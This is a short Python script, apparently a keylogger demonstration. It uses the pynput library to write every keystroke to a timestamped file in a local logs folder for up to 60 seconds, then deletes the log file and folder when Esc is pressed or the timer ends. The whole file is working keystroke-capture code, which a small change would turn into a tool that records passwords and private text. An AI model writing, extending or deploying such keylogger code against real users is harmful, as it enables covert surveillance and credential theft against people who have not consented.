from pynput.keyboard import Key, Listener
import logging
import time
import os
import shutil
import gc

# Logging config for files and directories
log_directory = 'logs'
if not os.path.exists(log_directory):
    os.makedirs(log_directory)

current_log_file = os.path.join(log_directory, f'keylogger_{int(time.time())}.txt')
logging.basicConfig(
    filename=current_log_file,
    level=logging.DEBUG,
    format='%(asctime)s --> %(message)s'
)

# Keystrokes
def on_press(key):
    logging.info(str(key))

def on_release(key):
    if key == Key.esc:
        delete_previous_log_file()
        try:
            shutil.rmtree(log_directory)
        except Exception:
            pass
        return False

# Delete logs
def delete_previous_log_file():
    gc.collect()
    logging.shutdown()
    if os.path.exists(current_log_file):
        try:
            os.remove(current_log_file)
        except PermissionError:
            pass

# Listener instance using a while loop for timer functionality
with Listener(on_press=on_press, on_release=on_release) as listener:
    start_time = time.time()
    while listener.running and time.time() - start_time < 60:
        time.sleep(1)
    listener.stop()
    listener.join()
    delete_previous_log_file()
    try:
        shutil.rmtree(log_directory)
    except Exception:
        pass